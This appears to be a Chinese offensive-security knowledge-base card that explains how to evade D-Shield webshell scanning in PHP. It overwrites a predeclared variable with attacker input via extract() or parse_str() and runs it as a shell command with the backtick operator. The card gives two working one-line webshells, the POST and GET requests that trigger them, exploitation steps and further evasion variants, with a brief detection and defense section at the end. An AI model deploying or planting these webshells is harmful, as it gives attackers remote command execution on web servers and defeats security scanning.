---
id: web-php-rce-webshell-extract-parse-str-overwrite-backtick-dshield
title: 变量覆盖过 D盾：extract($_POST) / parse_str 改写预声明变量，用反引号运算符执行命令
type: scenario
domain: web
path: web/php/rce
technique: webshell-extract-parse-str-overwrite-backtick
tags:
- php
- webshell
- dshield
- av-bypass
- var-overwrite
- extract
- parse_str
- backtick
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1368
  verified_at: '2026-12-18T17:00:01+08:00'
  notes: 已对照原文全文与 11 张截图核对：extract/parse_str 两段源码、反引号运算符 sink、D盾扫描 9 个文件 0 可疑（截图“检测文件数:9 发现可疑文件:0”）、查杀库 20190106222223、1.php POST a=dir 与 2.php?a=dir 目录回显、PHP 5.5.38（Windows 7 + phpstudy）均与原文一致；已修正“对一个文件扫描为 0 可疑”为“对 9 个样本文件扫描为 0 可疑”；已把正文中指向被拒草稿的 3 个空链接替换为既有覆盖卡（substr-split-concat-eval、nested-block-magical-method、name-rebuild-callback-goto-multilayer、callback-wrapper-variable-function-regex-bypass）。PoC 未执行；原文无版本标记，未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-webshell-extract-parse-str-overwrite-backtick-dshield/
draft: false
kb_aliases:
- extract 变量覆盖反引号
- parse_str 变量覆盖后门
- 反引号 webshell 过 D盾
- extract overwrite backtick webshell
- 变量覆盖 反引号 一句话
---

## 一句话结论

D盾等静态查杀主要按 `eval`/`assert`/`system` 等函数名和“请求参数直入 sink”的数据流匹配；把 sink 换成反引号运算符（`` `$a` ``，等价 shell_exec），并先用 `extract($b)`（`$b=$_POST`）或 `parse_str($b)`（`$b="a=".$_GET['a']`）把命令覆盖进一个预声明的普通变量 `$a`，源码里既无危险函数名也无 `$_POST` 直达 sink 的形态，2019 年初的 D盾规则库（20190106222223）对 9 个样本文件扫描为 0 可疑。

## 原理

- **反引号运算符**：PHP 的 `` `cmd` `` 等价 `shell_exec(cmd)`（受 shell_exec 是否被禁用影响）。里面写变量 `` `$a` `` 时，`$a` 的值就是 shell 命令；这样源码没有 `system(`/`shell_exec(` 关键字。
- **extract 变量覆盖**：`$a=1; $b=$_POST; extract($b); print_r(\`$a\`);`——`extract()` 默认 EXTR_OVERWRITE，把 POST 里的同名键写进当前符号表，`$a` 被用户提交的命令覆盖。方法名 `extract` 与 `$_POST` 分开出现（`$b=$_POST` 再 `extract($b)`），不是 `extract($_POST)` 这种被规则收录的直连写法。
- **parse_str 变量覆盖**：`$a=1; $b="a=".$_GET['a']; parse_str($b); print_r(\`$a\`);`——`parse_str()` 只传一个参数时把查询串解析成同作用域变量（`a=命令` → `$a=命令`），于是预声明的 `$a` 被赋成命令后由反引号执行。
- **为什么能过**：静态查杀看不到 `$_POST/$_GET` 直接流进危险函数；`print_r` 本身无害；`extract`/`parse_str` 和反引号不在常见“一句话后门”特征表里。执行入口是变量值本身，只有运行时才知道 `$a` 是命令。
- **实测环境**：原文用 PHP 5.5.38（Windows 7 + phpstudy），D盾扫描 9 个文件 0 可疑；`1.php` POST `a=dir` 回显目录列表，`2.php?a=dir` 同理。

## 触发条件

- 恶意 PHP 文件已上传/写入并可被 Web 访问。
- PHP 未禁用 `shell_exec`（反引号依赖它）、未禁用 `extract`/`parse_str`。
- 静态查杀以关键字/数据流规则为主（D盾 2019 年初规则库）。
- 攻击者能提交 POST/GET 参数。

## 利用步骤

1. 落地任一文件：
   - `extract` 版：`<?php $a=1;$b=$_POST;extract($b);print_r(\`$a\`)?>`
   - `parse_str` 版：`<?php $a=1;$b="a=".$_GET['a'];parse_str($b);print_r(\`$a\`)?>`
2. `extract` 版 POST `a=dir`（或 `a=whoami`）；`parse_str` 版 GET `?a=dir`。
3. 反引号执行命令，`print_r` 回显结果。

## PoC

```php
<?php  $a=1;$b=$_POST;extract($b);print_r(`$a`)?>
```

```php
<?php  $a=1;$b="a=".$_GET['a'];parse_str($b);print_r(`$a`)?>
```

```http
POST /1.php  a=dir
GET  /2.php?a=dir
```

## 变体与关联

- 变体：`$b=$_REQUEST` / `$b=$_COOKIE`；`extract($b, EXTR_OVERWRITE)`；`parse_str("a=".$_POST['a'], $out)` 配 `$out['a']`。
- 变体：反引号可换 `shell_exec($a)`、`popen`、`passthru` 等未被规则匹配的调用形态。
- 关联：extract 只覆盖已声明变量的 EXTR_IF_EXISTS 变体见 [[web-php-rce-webshell-extract-if-exists-predeclared-var-eval]]；变量函数/字符串混淆后门见 [[web-php-rce-obfuscated-backdoor-variable-function-tricks]]；其它 D盾 绕过见 [[web-php-rce-webshell-substr-split-concat-eval-dshield-evasion]]（eval 参数拼接）、[[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]（魔术方法内 eval）、[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]] 与 [[web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass]]（回调 assert）。
- 边界：shell_exec 被 disable_functions / 禁用反引号时失效；较新 D盾规则可能已收录这两段原文特征。

## 检测与防御

- 检测：文件出现 `extract(`、`parse_str(`（单参数）与反引号运算符组合；`$_POST`/`$_GET` 经 `extract`/`parse_str` 进入变量后用于反引号/命令执行的语法树模式。
- 防御：`disable_functions` 关 `shell_exec` 等；上传白名单 + 静态查杀按 AST/数据流而非关键字；对 `extract`/`parse_str` 单参数用法与反引号运算符做警示。
